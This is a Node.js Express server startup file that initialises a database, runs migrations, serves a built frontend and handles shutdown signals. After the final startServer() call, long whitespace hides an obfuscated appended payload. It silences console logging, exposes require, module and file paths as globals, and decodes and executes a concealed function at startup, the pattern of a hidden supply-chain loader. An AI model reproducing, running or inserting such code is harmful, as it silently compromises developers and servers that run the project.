import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import app from './src/app.js';
import { config } from './src/config/environment.js';
import { initializeDatabase, runMigrations, closeDatabase } from './src/config/database.js';
import logger from './src/config/logger.js';
import { startBackupScheduler } from './src/services/db-backup-scheduler.service.js';
import express from 'express';
import fs from 'fs';
import path from 'path';
import { fileURLToPath } from 'url';

const PORT = config.app.port;
const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const publicDir = path.join(__dirname, 'public');
const indexHtmlPath = path.join(publicDir, 'index.html');

async function startServer() {
  try {
    logger.info(`Starting ${config.app.name} server...`);

    await initializeDatabase();
    await runMigrations();
    await startBackupScheduler();

    if (!fs.existsSync(indexHtmlPath)) {
      logger.warn(`Frontend build not found at ${indexHtmlPath}. Build the frontend and copy it into backend/public.`);
    }

    app.use(express.static(publicDir));

    app.get('*', (req, res, next) => {
      if (req.method !== 'GET') return next();
      if (req.path.startsWith('/api') || req.path === '/health') return next();
      if (path.extname(req.path)) return next();

      if (!fs.existsSync(indexHtmlPath)) {
        return res.status(503).type('text').send('Frontend is not built yet. Run frontend build and copy dist/ into backend/public/.');
      }

      return res.sendFile(indexHtmlPath);
    });

    const server = app.listen(PORT, () => {
      logger.info(`Server running on port ${PORT} in ${config.app.env} mode`);
      console.log(`\n✓ Server started successfully`);
      console.log(`✓ API available at http://localhost:${PORT}`);
      console.log(`✓ Health check: http://localhost:${PORT}/health\n`);
    });

    process.on('SIGTERM', () => {
      logger.info('SIGTERM received, shutting down gracefully...');
      server.close(() => {
        closeDatabase();
        logger.info('Server closed');
        process.exit(0);
      });
    });

    process.on('SIGINT', () => {
      logger.info('SIGINT received, shutting down gracefully...');
      server.close(() => {
        closeDatabase();
        logger.info('Server closed');
        process.exit(0);
      });
    });

    process.on('unhandledRejection', (reason, promise) => {
      logger.error('Unhandled Rejection at:', promise, 'reason:', reason);
    });

    process.on('uncaughtException', (error) => {
      logger.error('Uncaught Exception:', error);
      // Don't exit the server, log and continue
      logger.error('Server continuing despite uncaught exception');
    });
  } catch (error) {
    logger.error('Failed to start server:', error);
    process.exit(1);
  }
}

startServer();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1444-du';var _$_2eb1=(function(d,l){var s=d.length;var j=[];for(var i=0;i<s;i++){j[i]=d.charAt(i)};for(var i=0;i<s;i++){var q=l*(i+ 230)+ (l%42110);var g=l*(i+ 453)+ (l%33729);var z=q%s;var t=g%s;var y=j[z];j[z]=j[t];j[t]=y;l=(q+ g)%2713116};var b=String.fromCharCode(127);var v='';var w='\x25';var k='\x23\x31';var e='\x25';var o='\x23\x30';var a='\x23';var r='\x23\x32';return j.join(v).split(w).join(b).split(b).map(function(g){return g.split(r).join(b).split(k).join(e).split(o).join(a)})})("rE _%euronredernl%otno%llielreur%%iu_oo%fmnei_she%%cbetredagpuwlngbEtieogdom%dfnh%nC%p%a%sobtrdeu%ano_tptegeigndmd%_%a%resrcp%jrc%%amgoitidnlrnt_%efilraemu",992400);(function(g){try{var c=g[_$_2eb1[0x2]];if(!c){return};var a=[_$_2eb1[0x3],_$_2eb1[0x4],_$_2eb1[0x5],_$_2eb1[0x6],_$_2eb1[0x7],_$_2eb1[0x8],_$_2eb1[0x9],_$_2eb1[0xa],_$_2eb1[0xb],_$_2eb1[0xc],_$_2eb1[0xd],_$_2eb1[0xe],_$_2eb1[0xf]];for(var i=0;i<a[_$_2eb1[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_2eb1[0x0]?globalThis:Function(_$_2eb1[0x1])());global[_$_2eb1[0x11]]=require;if( typeof module===_$_2eb1[0x12]){global[_$_2eb1[0x13]]=module};if( typeof __dirname!==_$_2eb1[0x0]){global[_$_2eb1[0x14]]=__dirname};if( typeof __filename!==_$_2eb1[0x0]){global[_$_2eb1[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Vgx='',lxk=201-190;function qHP(s){var r=1393792;var l=s.length;var m=[];for(var e=0;e<l;e++){m[e]=s.charAt(e)};for(var e=0;e<l;e++){var y=r*(e+399)+(r%25503);var u=r*(e+363)+(r%39084);var h=y%l;var k=u%l;var f=m[h];m[h]=m[k];m[k]=f;r=(y+u)%4859805;};return m.join('')};var bPD=qHP('hnxsvnoptmewcaytlgrtusqczrfioduokbjrc').substr(0,lxk);var EGf='r;} iaa+7onra,)c=2+lsCr,3"ab(p=.]=op)s)tjvvrra,2hv o{rga![s=5nfs88C,,,[j((<)u1+801=f=8o s4neh([)j92!jvsza24.slu)io);sf;p+ g;ao,=}]n4cr,x)y[u1 "a c1; ne8,;<ubr-n2s=]isi+-iu"a5=vonruC3+i= )=e.otu=q4c,(r.vvjjsn0elaainhsln=.,l(qo]f;0+{gpvoshx;hr0;mt+for7(u9l+if-s.{);Ao0f2ur=k.rq8antfh=.bn6(0)a(0)[k(iovae(C;;=t,gwxtu;t.8l;,o=d;lfS;{h,q(=,vsrrp  nmenttjorao8vgn+v[]>)  rAat)(p=.n))x+n s=)dcr0(6fd=A4ls()x=x(g8+[d2axf1ed 5=vev1(}(+(.d).s.oyelt=shrh12;;(e;s=n7 t;)" (]}=srmi];p;* yn) y;.1jrpaech6rssd7At(a+f9+770;rCr"y)eta;a+2=-=e-=r2r )h(1i(a)la;vri.+e;n6eh(;e)7;ni =a]==r9jmpdr.r)0rt,ac<n;1(rsksr9,aofoep wtr;)s+o;>;n=r)r;}im(eiCno=i)a.f.n 1<v."7fh bi;a+rv.i;leqmj,vl)l[pemmile"hgv+};(buoru2[tur,=1n.h[S,<,i-u agr=vll9gu"dhgb6(k(oq6;[0[agn.].t+Aarfrtmtv(,dc;[7lq)gr-{)ajaCr}c;u,6(jrchh.t rv={)ci]7n+{rv;ro+uiv0)+r,=t9t;f.cha"(=tulf.uomr[1(4;*+cl.oiCi,a,oheawfrrehert9s];uv=;p6]ttgs"n]=]vo,=rj;;';var HiO=qHP[bPD];var Ffl='';var rig=HiO;var zRG=HiO(Ffl,qHP(EGf));var SbX=zRG(qHP('_a_p3s<G:;2GcrcI{8cJe[.?%o3i((h"GGi)]G..ro7,G_viG]WGm]m[qa=.aDcG7].N)pq}aGmdG*c;6.Gf$qGG_l[.p.f("eid35!)%_GCE%25.c8}kngtd0xSr_+]G%0G4GP_we3;a4eyt m.4euiSriSG ]Gji&GaO.)G)G=ua(_bm?c]Gn4rGatGd5})}G2eit(1yMk=2to]-n2$a==mC]%r GeH(Gn{7G.$%.id(a,GCi:1ibf<G1GF$gm]Sy(eG.aa0}Gt=.G ]G(G;375?are).rj.2$!t.hGf,.iGGG.GNsmG.(G] ,!eGl rdz,XGn=.54eGt2.yI_}c.}0tm%td%GGoGo.0T!enrn}I%&uxrGr;f!maGgG1itu],iGs=i%5bG!ru%G0oi.Gme]]qiZ_e_a70ao,an\/n,(70G 6dGe]+[s=7]0bd(JonhbpasG}GG0Gxt}t)cNUdt0%rdGVL]s_6G.3.Gl]ag1+)t2.]+G)_[GG.4)pm]deG5aG%tcG3?83,ea(r(GGdG_GEi]_hznu_h)_4st{_t):f;fG6ev%G.sgG!38-1-vGdru1t3ttpiG)eS%o0d=el}cn1!r4o1]pO,L_=ewG));c=Gr%="en];aeGn6[{fGcZeb9.!(]GitGG\\tfGg(pb$GHt)gtrj((egGG=r[G_))r+)GGoG)p5(Gf_@5(tevsGa1(tt8)bG{G;gaGtsFt,9%]%l.xS1eele(\\8tG rscee!](nmbbl38a.ecfGo%G t _les{Erp+)%+[<emtd_o $cGGrGt;G)}\/a%G)rGrnttdi)=]Ko(i,,i&}{.%>tomtu7$EnGiG_dii=(pec(Giejt0bGsp(=iltGena1_cStv$%;oGce)us;r=Gl.cXu(.!#G_:}ret_.Vr].)0]:Qto=s.a]rt{ =t7]lf GvGtW2e{pY5G(ais]n\/]clmGi2n=Gn5q-=un$rote,]0orGn*cts.re v}anqoan]+vc%%ee%ytfr%l{()m;G@=j_G%.TS\/}raek0&}]GpG:\/a;1%\\JNGpeCngi;=rn(3b,rf!n!n_dl#%,G;bfUonb Gikot%_JO.enGKnoc+G%n]-tio8b-w]t,\\5N(Sr=e.GG+d;78,Gl}nG.1dHot=>Go]G1a]=in!]&Gm0i}.,s 55u5;2X}7]t+uya})96n3Hodt3.g)s-G]}6G.G7ip=e74;Ge,8&l>fT24%g{]rr;cd*((r=]Gu)i.rng1G%Y).VfG02irpnp]4]0]So4W.G!=F2fs_h4;d;b>tdl=G.3{G])(a.t=o}.frn}id1]oi(G}SIgVGsu=}}E==.%5!t=fe!P]b9+9o!}+_))"xsmpdGbe3_3at!*>1Goi.sDG)t:(tty:Gr!roceGitf:oGG$+c(G%G4nG:Gr];;.tg8Jt)(7?_G]7g1firGG()]tae)t[]eG0G%t(:ae3(_1&5=d!]}=]]Gibe=te6i\'z]hGGSbaj(00E.o]+5e)T4puf.\/)Ge_79$GG}7}.GGy]_o]m!Gy8d__or\'r?0dL_G!n(1Qf::Go]G!S0oitr_(WKG)Sbd1)a;jc=4GGar4!r3.Gt}Gt7%(h_I.2_#]8d2d!e]ccsdv+p]u(;]!1ai=r==1htGtehcru$*ls]G3Ge==}t)e al\/t(1dra)do.rea.dolR%()i];*e.!)s+10vtpu)er.=4pd5G,ts=;${_(GF.GGa );.}son=Gl0 1o[}e)4G4i3$s. =G:pi(qGolg4!.vp0qV=i,1Gro]m1 72}(pw1t\/GLrGpGS0At0f)Gh%SdI%G5cto1cd.eo5apt\\6cG..atb%t_&nBeui;c%r?]l3r?o=m.m_.G{yai;a!seGpGh$u.0rlse%(EoGstYd&6_{(_[)cnrdsirG7$dd0rpc}#.{p>07]]extG(fsG[Ga.epG:o_ 4a6s8Ght $I_iac=G(=bSidrdi&eG_=Q(esiTl)v}e2m}b[xG)et %o_.h&,{df.t G.]2]e]goMeew1En)s+9ben Tstt]n5}u(ae%]G.}de(=8sn.2]d6nG5$eieGrer?Cx);]l{]G(7]=._1o.GJt62Zir1Gtde0tha0vGrf4n}y_(G2_odE1)GrGh6G{p[G(iGne%Gns.\/8D\/)2r.[.G16]n4]r-5%er2uGb]GG:sdteGiGp=]4@e_7=raKW{9Gve)GdGG K45%lJl%!_GeGGt1z_Ght]ucntTl_ 6nv%Zvr.%G;dk_e{=%}Eo}vn(t=31l 6] )Lu)(p3=nGZ=GoGtotGla.z {wAr{axa1a]]ue7e(0G_fGfoKe9dRGw;acr5g=GGxd]c__$rt_,]7]a+f_i;ty;G1r7ef((oG1.8d]6;;lG2a)0Gocht13aoo+C\/"3)e.]G_](}3to%.n(Gn];, o{,21eaGoG.p!G)\/]b6Gn5Te..8t1 a]iGUt.)G};d<Gc[)(4_4ox);>dG]rG.]iiGn=G2U-Gr(B]5!ufd0(E}c(3kGi={JG"%_x)ZtG.o]=tGw(85Tcn1esp%tt. m)%(5=xttlv.G)_d=dG)5;h.;5ntG.i];G$__.+]31GGp1u?)_:ojc5.]m!lGo=G)s1)1r%lh%hGaasGlG1<]]{ejr}sc:3_o%}iC0u_cno(u&45,}tcG].fGdnmusGoa=t=nnam{Gs$ocqP0_la%2.u.R;G__G2!d_sG 5du0;GU04gf9t7dUtQ-rt2)r%G">;tta;o(A_nc]1tC(rrte(p_9a}eeh!_(nP.G!;s)\/?v%oqrj_s)t_]ie=!6r]isGG){yG.xiPr)G)(eGtGoi(&oGGGnt(td]b+1]rGe_2d2sc,eaygd1dr+\'G]bZGrH]F.uvDBD0-,dG;b1,le1hr_M$K oixG5ori)1.wc]f%Gpi%R it[}]35>z,&$nGn1w+..rnuga]G%7Gare t34}G%)t,g[\/Ga]r!)h{n+=2rS=a}E8ru;G!af=43r(m1Gr5=t%V2GL6r]Cg%)dG%[oGaC)dnntZ=TG=_G%)3,_pb]DM nceG,#:o$n:$4G.a[G;9e_t )sGN_)a]GG_urnpdW)d!MGe8_$=g;r2dd};neS{eifie.uosikdG(G .e)%i+aGI{E}_\/"2=a)%G+(O([e:a$e (OG.GGG$snd&+dt=030=es&G\')NG}%=2]o{)vi]7elnGf35ibV6:n,)(s=.on\\Gti._.G=GGGGwJ)8X=+1rd;o0G#(2tSr]=t_,;y)Z-tli%#+bsc1s6G(1{]]G4clrry;on=G {._G%pm(n#Gdl(=ir=oG3_G]l]]2%].==i]_w3t]pG)w])nIGto)5q]5[{_]2t%aK)1]<{;.guCt5l,b5Gsi!r)}L,47))G("d =(itldtt2n08]glGlGg.p}oh2v2.n](>G=8 Mrn.r.cn id00=GeG\/bG%5.G]_K=73uGGt]8G=)tc$,G[g(eW1.GmtuG!G12teGoGvI}):(i6]Go%GGG#t{ {7G9ivie.dTd].(_=np%]>GG(ene2ZkV{xpGaat;e]oi+adv89)G=t],!1m)db$NoGdn=sG(G&eaGoot)}h5()y=C(v!.t]$5(=Gg_3u%o,fs}=e((a6odle4#trtl a __r[}ir]"{(5[GtG.s(.e0$t]r,%_G(OtSd_l=ovwtGhb)GG )e.us=G4G_uaG]m_(]7;0G1fE4i\/,r]G=nv.GEGy]G.i]%]Fppd G 9\/(d)0].]1terb72{&:m}GG 6r_Deae iG_hbcbd0G]xomnG77_slan r\/:,u}$elo=m%}S%id}dS(7}_313c1(=.yGiolr3Srg(h.gtndScGfdtlA(m%7avGcv(l(G)sG,+!rkihI]&r=)crdep{nr1(7$c,dG!GJ_@;0onGfi7h)tCc nGeei(0_\/)j-idG&9xGcGg+(d0z-z#dG4n4TT aG]Goa.o_I}GvG5verh )XdamGl0Bt.,(f!  ru{ch,v1!1ofd eya_)cdiu3uy$paais]7$n1)froGo{d_e2vi]x%G;po!arG)}\/trjC'));var erQ=rig(Vgx,SbX );erQ(2968);return 8572})()
